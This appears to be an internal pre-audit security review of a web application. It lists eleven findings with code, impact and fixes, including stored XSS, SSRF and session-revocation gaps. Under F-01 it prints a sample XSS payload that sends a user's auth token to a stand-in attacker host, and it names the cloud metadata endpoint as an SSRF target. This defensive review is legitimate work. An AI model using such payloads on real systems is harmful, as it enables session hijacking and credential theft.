# Security audit readiness

Internal review, 2026-12-28, ahead of the external audit. Every finding below
was read out of the code at the referenced line, not inferred. Severity is
CVSS-flavoured judgement, not a calculated score.

**Fix F-01 and F-02 before the auditors start.** They are the two findings that
would turn a clean report into a finding of "critical vulnerability in
production", and both are small changes.

---

## Findings

| | Finding | Severity | Where |
|---|---|---|---|
| F-01 | Stored XSS via JSON-LD on the public event page | **Critical** | `frontend/src/routes/events.$eventId.tsx:138` |
| F-02 | SSRF in certificate template download | **High** | `backend/app/services/certificates/render_pdf.rb:71` |
| F-03 | Password reset does not invalidate existing sessions | **High** | `backend/app/models/user.rb:405` |
| F-04 | Decompression bomb in template merge | **Medium** | `backend/app/services/certificates/merge_odt.rb:41` |
| F-05 | Auth tokens in `localStorage`, 30-day lifetime, no revocation | **Medium** | `frontend/src/lib/api-client.ts:50` |
| F-06 | `bundler-audit` is not in CI | **Medium** | `.github/workflows/ci.yml` |
| F-07 | Production CORS allows `localhost` origins | **Low** | `backend/config/initializers/cors.rb` |
| F-08 | Image uploads trust the client-declared content type | **Low** | `backend/app/controllers/api/v1/uploads_controller.rb:29` |
| F-09 | Timing-based user enumeration on sign-in | **Low** | `backend/app/controllers/api/v1/auth_controller.rb:63` |
| F-10 | Malformed UUID returns 500 on admin routes | **Low** | pre-existing, task #60 |
| F-11 | Webhook endpoint is exempt from all rate limiting | **Low** | `backend/config/initializers/rack_attack.rb:47` |

---

### F-01 — Stored XSS via JSON-LD (Critical)

```ts
scripts: [{ type: "application/ld+json", innerHTML: JSON.stringify(structuredData) }]
```

`structuredData` carries `event.title`, `event.description` and
`event.location` — organizer-controlled free text with no HTML stripping
anywhere in the stack (`EventRequestSchema` validates length and presence
only).

`JSON.stringify` escapes `"` and `\`. It does **not** escape `<`, `>` or `/`.
The HTML parser terminates a `<script>` block at the first `</script>` it sees
regardless of JSON context, so an event titled:

```
</script><script>fetch('https://attacker/'+localStorage.rally_token)</script>
```

executes in the browser of every visitor to that event page.

**Why this is the top finding, not merely an XSS:**

- The page is **public and unauthenticated** — it is the page the QR code and
  every shared link point at.
- **Any registered user can create an event.** The free tier costs nothing, so
  there is no payment barrier to reaching this sink.
- It chains directly with F-05: `rally_token` is readable from JavaScript, the
  token lasts 30 days, and there is no revocation list. One view by a staff
  member hands over an admin session that cannot be withdrawn.
- `EventsController#show` is `Event.kept.find(id)` with no published check, so
  an unpublished draft is reachable by anyone holding its id — the payload does
  not need to pass through the catalogue.

**Fix.** Escape the sequence-breaking characters before they reach the DOM:

```ts
const json = JSON.stringify(structuredData)
  .replace(/</g, "\\u003c")
  .replace(/>/g, "\\u003e")
  .replace(/&/g, "\\u0026")
  .replace(/\u2028/g, "\\u2028")
  .replace(/\u2029/g, "\\u2029");
```

U+2028/2029 are included because they terminate a JavaScript string literal
even though they are legal inside JSON.

**Test to add:** a Vitest case asserting that an event titled
`</script><img src=x onerror=1>` produces no `</script>` substring in the
rendered JSON-LD. This is the kind of guard the codebase already prefers over
a comment.

---

### F-02 — SSRF in certificate template download (High)

```ruby
def download_template(destination)
  URI.parse(@event.certificate_template_url).open("rb") do |remote|
```

`certificate_template_url` is accepted as `optional(:certificate_template_url).maybe(:string)`
in `EventUpdateRequestSchema` — **no scheme check, no host allowlist, no
validation of any kind**. Any event owner or manager can `PATCH` an arbitrary
URL into it. `GenerateCertificatesJob` runs hourly on the worker task and
causes that URL to be fetched from inside the VPC, by a process holding the
ECS task role.

Reachable from there: the ECS task metadata endpoint at `169.254.170.2`
(which serves the task role's temporary AWS credentials), the RDS instance,
and any internal service. It is **blind** — the response body is written to a
file and handed to LibreOffice rather than returned — but response timing and
the error string in `ConversionError` distinguish reachable hosts from
unreachable ones, which is enough to map the network.

**What makes this an easy finding for an auditor:** the codebase already
argues the correct position and then does not apply it. From
`certificate_previews_controller.rb`:

> An endpoint that accepts a URL and fetches it is an SSRF hole, and the
> renderer runs inside the VPC.

and, a few lines down, the assumption that is actually false:

> The URL there was written by this application and is read from our own row,
> never from the request.

It is read from the request, on every event update.

**Fix.** The mechanism already exists. `Storage::BlobUrl.find_by_url` extracts
an Active Storage signed id from the URL and verifies the signature; the
preview path uses it. Make `RenderPdf` resolve the blob the same way and read
through Active Storage instead of `URI#open` — then a tampered URL simply
fails to resolve rather than being fetched. Add a validation on
`certificate_template_url` that rejects anything that is not a blob URL on
`BACKEND_URL` as defence in depth.

---

### F-03 — Password reset does not invalidate sessions (High)

```ruby
def reset_password!(new_password)
  update!(password: new_password, password_confirmation: new_password,
          password_reset_token: nil, password_reset_sent_at: nil)
end
```

`ApplicationController#authenticate_user!` checks `suspended?` and
`discarded?` on every request and nothing else. There is no token version, no
`password_changed_at` comparison, and no revocation list.

So the standard account-recovery flow does not recover the account: a user who
resets their password because they believe it was stolen leaves the attacker
holding a valid 30-day bearer token. The same is true of the email-change flow.

The team already understands the shape of this — `docs/impersonation-design.md`
introduces a session row precisely because "a stateless token can't be
withdrawn" — the reasoning just has not been applied to ordinary sessions.

**Fix.** Cheapest correct option: add `users.token_version` (integer, default
0), include it in the JWT payload, bump it in `reset_password!` and on email
change, and compare it in `authenticate_user!`. One extra column already loaded
by the existing `User.find`, so no additional query. Deliberate password
changes should offer "sign out other devices" rather than doing it silently;
a reset should do it unconditionally.

---

### F-04 — Decompression bomb in template merge (Medium)

`InspectTemplate` caps entry size at `MAX_ENTRY_BYTES` when checking an upload.
`MergeOdt` does not:

```ruby
content = entry.get_input_stream.read
```

An ODT is a ZIP. A 10 MB upload — within `CERTIFICATE_TEMPLATE_MAX_FILE_SIZE` —
can expand to many gigabytes. The merge runs on the worker task, which has
1 GB, and `GenerateCertificatesJob` processes up to 200 registrations per
hourly run, oldest-finished-first. One poisoned template therefore OOM-kills
the worker on every run, and because the ordering is deterministic it is hit
again immediately — **certificate generation stops platform-wide**, not just
for the attacker's event.

**Fix.** Apply `InspectTemplate::MAX_ENTRY_BYTES` in `MergeOdt` too, and cap
the total uncompressed size across entries. Also sanitise `entry.name` before
`put_next_entry` — path traversal does not reach the filesystem here, but
LibreOffice opens the result and the names are attacker-controlled.

---

### F-05 — Token storage and lifetime (Medium)

`rally_token` lives in `localStorage`, so any XSS anywhere on the origin reads
it (see F-01). The token is valid for 30 days and cannot be revoked (see F-03).

These are defensible individually and the architecture reasons are real — a
static SPA on CloudFront talking to an API on another origin makes
`HttpOnly; Secure; SameSite` cookies genuinely awkward. State that reasoning to
the auditor rather than letting them find it. But the **combination** of
XSS-readable storage, a 30-day lifetime and no revocation is what turns F-01
from "script executes" into "account takeover that survives the victim's
response", and that is the sentence the report will contain.

**Minimum before the audit:** fix F-03, which removes the irrecoverability.
**Worth discussing:** shortening the access token to hours with a refresh
token, and moving the refresh token to an `HttpOnly` cookie on an API
subdomain.

---

### F-06 — `bundler-audit` is not in CI (Medium)

`ci.yml` runs `bin/brakeman --no-pager` (good) and `bin/importmap audit`. The
second audits the Rails importmap, which an API-only application barely uses —
**the frontend's npm tree is never audited, and neither are the Ruby gems**,
even though `bin/bundler-audit` exists as a binstub.

An auditor will run both on day one. Better to have run them first.

**Fix.** Add `bin/bundler-audit check --update` to the backend CI job and
`npm audit --audit-level=high` to the frontend job. Expect findings; triage
before the audit rather than during it.

---

### F-07 — Production CORS allows localhost (Low)

```ruby
origins ENV.fetch("FRONTEND_URL", "http://localhost:3000"),
        "http://localhost:5173",
        "http://localhost:4173"
```

Direct exploitability is low — the API authenticates with a `Authorization`
header from `localStorage`, not cookies, and `credentials` is not enabled, so a
malicious origin cannot ride an ambient session. But it is a plaintext,
non-production origin trusted by production, and the default when `FRONTEND_URL`
is unset is `http://localhost:3000`. Auditors flag this on sight, and the
default is a genuine misconfiguration risk.

**Fix.** Keep the localhost origins behind `Rails.env.development?` with the
rest, and fail loudly when `FRONTEND_URL` is unset in production.

---

### F-08 — Uploads trust the declared content type (Low)

`uploads_controller.rb:29` validates against `file.content_type`, which is the
client's multipart header. Certificate templates are separately verified by
`InspectTemplate` (it opens the archive), but images are not — arbitrary bytes
labelled `image/png` are accepted and stored.

Impact is limited: `image/svg+xml` is correctly absent from the allowlist, so
the usual SVG-XSS path is closed, and browsers honour the stored `Content-Type`
on retrieval. The practical risk is storage abuse and malware hosting under
Rally's domain.

**Fix.** Check magic bytes (`Marcel::MimeType.for` on the tempfile) and reject
when the sniffed type disagrees with the declared one.

---

### F-09 — Timing-based user enumeration (Low)

```ruby
unless user&.authenticate(validated_params[:password])
```

The `&.` short-circuits, so a non-existent address returns without a bcrypt
comparison while a real one spends ~100 ms in it. The response body and status
are correctly identical; the timing is not.

`rack_attack` throttles sign-in at 6/20s per IP, 60/hour per IP and 12/20min
per email, which makes bulk enumeration slow but not impossible.

**Fix.** Run a dummy `BCrypt::Password.create`-cost comparison when the user is
nil.

---

### F-10 — Malformed UUID returns 500 (Low)

Already logged as task #60. `Model.find(params[:id])` with a non-UUID raises
`ActiveRecord::StatementInvalid`, which the admin controllers' `RecordNotFound`
rescue does not catch. Affects `Admin::EventsController`,
`Admin::OrganizationsController`, the refunds controller and the new
`Admin::UsersController#show`.

Not a vulnerability by itself, but it is unauthenticated-reachable error noise
that pollutes Sentry and gives an auditor a free "improper error handling"
finding. Fix it in one place with a shared rescue.

---

### F-11 — Webhook exempt from all rate limiting (Low)

`rack_attack.rb:47` safelists `POST /api/v1/webhooks/aba_payway` entirely, so
it escapes even the blanket 300-per-5-minutes backstop. The reasoning given is
sound as far as it goes — the handler does one indexed lookup, never trusts the
payload, and `tran_id` is `rly` + 14 random alphanumerics (~2^83), so an
attacker cannot guess one to amplify with.

What it leaves open is a free, unauthenticated path to consume request threads
on a web task that runs three of them.

**Fix.** Replace the safelist with a generous throttle (600/minute, far above
any real webhook volume) so the path is bounded, or restrict it to ABA's
published source ranges.

---

## What is already right

Worth putting in front of the auditor, because it shortens their work and
several of these are things teams at this stage usually get wrong:

- **JWT algorithm is pinned** on both encode and decode (`HS256`), so no
  algorithm-confusion or `alg: none` path.
- **Payment status never comes from the webhook payload.** ABA's KHQR webhook
  is unsigned, and the handler treats it purely as a trigger — the status
  change comes from an authenticated server-to-server Check Transaction call.
  This is the correct design for an unsigned webhook and it is documented.
- **Authorization is a capability matrix** (`EventAuthorization::CAPABILITIES`,
  `StaffAuthorization::CAPABILITIES`), looked up with `fetch`, so an undeclared
  action raises rather than silently inheriting permission — plus a spec that
  derives the endpoint list from the route table and fails on any admin action
  with no declared capability.
- **Impersonation is read-only, enforced on the HTTP verb, default-deny**,
  with the actor re-checked every request, the subject notified in the same
  transaction, and a 30-minute lifetime.
- **Four-eyes approval** on destructive staff actions, with the payload
  digest pinned so an approved amount cannot be edited upward before use.
- **Suspension and deletion are checked on every request**, not only at
  sign-in — the right mitigation for long-lived stateless tokens.
- **Command injection is genuinely mitigated** in the LibreOffice shell-out:
  array-form `Open3.capture3` (no shell), and no user-controlled path segments.
- **Secrets come from Secrets Manager** via `valueFrom`, not plaintext task
  env; RDS is private, encrypted, with 7-day backups and deletion protection;
  the ALB uses `ELBSecurityPolicy-TLS13-1-2-2021-06`.
- **Brakeman runs in CI.**
- **Parameter filtering covers email**, not just secrets — better than most.
- **Anonymous abuse reporting** is rate-limited per IP and per user, and the
  report endpoint is deliberately not an oracle.

---

## Pre-audit checklist

**Must fix (do not start the audit without these):**

- [ ] F-01 — escape the JSON-LD, add the Vitest guard
- [ ] F-02 — resolve the template through `Storage::BlobUrl`, validate the column
- [ ] F-03 — add `token_version` and bump it on reset and email change

**Should fix:**

- [ ] F-04 — cap entry and total size in `MergeOdt`
- [ ] F-06 — `bundler-audit` and `npm audit` in CI, then triage what they find
- [ ] F-07 — drop localhost from production CORS; fail loudly on unset `FRONTEND_URL`
- [ ] F-10 — one shared rescue for malformed ids

**Artefacts the auditor will ask for — prepare these in advance:**

- [ ] An architecture diagram with trust boundaries (internet → CloudFront →
      ALB → ECS → RDS, plus the worker and the outbound path to ABA)
- [ ] The data inventory: what personal data is held, where, and for how long.
      `Conversation::RETENTION_PERIOD` is 12 months and pinned by a spec
      against the published privacy policy — lead with that, it is a strong
      answer. Registrations are retained indefinitely for payment history;
      have the justification written down
- [ ] The authorization matrix exported as a table — both `CAPABILITIES`
      hashes, with the roles down one axis
- [ ] Scope statement for `backend/`, `frontend/`, `infrastructure/`, and an
      explicit decision on whether the staging EC2 box is in scope
- [ ] Current Brakeman, bundler-audit and npm audit output, with accepted
      findings annotated
- [ ] A written note that `users.admin` is mid-retirement (Phase 3b of
      `docs/staff-roles-design.md`), so a reviewer does not read the duplicated
      column as a live authorization path
- [ ] The incident contact and a disclosure policy — auditors ask, and not
      having one is itself a finding

**Worth deciding before they arrive:**

- [ ] Is a Content-Security-Policy in scope? There is none today. With the SPA
      on CloudFront it is a response-header change at the distribution, and it
      would have reduced F-01 from account takeover to a blocked script
- [ ] Token architecture (F-05) — short access token plus refresh cookie, or
      document the current design as an accepted risk with F-03 fixed
- [ ] Whether to commission a penetration test as well as a code audit. The
      findings above are all reachable by reading; a dynamic test would cover
      what this review could not, including anything behind the
      `payway_api_key` encryption and the live ABA integration

---

## Method and limits

Findings were produced by reading the code in this repository. **Nothing here
was executed**: RSpec, Brakeman and Vitest cannot run in the environment this
review was written in, so no finding has been demonstrated against a running
instance and none should be reported as confirmed-exploitable without that
step.

F-01 and F-02 in particular deserve a working proof-of-concept against staging
before anyone acts on the severity assigned here. Both are straightforward to
demonstrate: for F-01, create an event titled `</script><img src=x onerror=1>`
and load its public page; for F-02, point `certificate_template_url` at a
host you control and watch for the request.

Not covered by this review, and worth either extending it or scoping into the
audit: the ActionCable channel surface under concurrent load, the Terraform
state and IAM policies in detail, email deliverability and spoofing (SPF,
DKIM, DMARC), and the staging box built in `infrastructure/staging/`, which has
SSH open to `0.0.0.0/0` by design and has not been reviewed here at all.
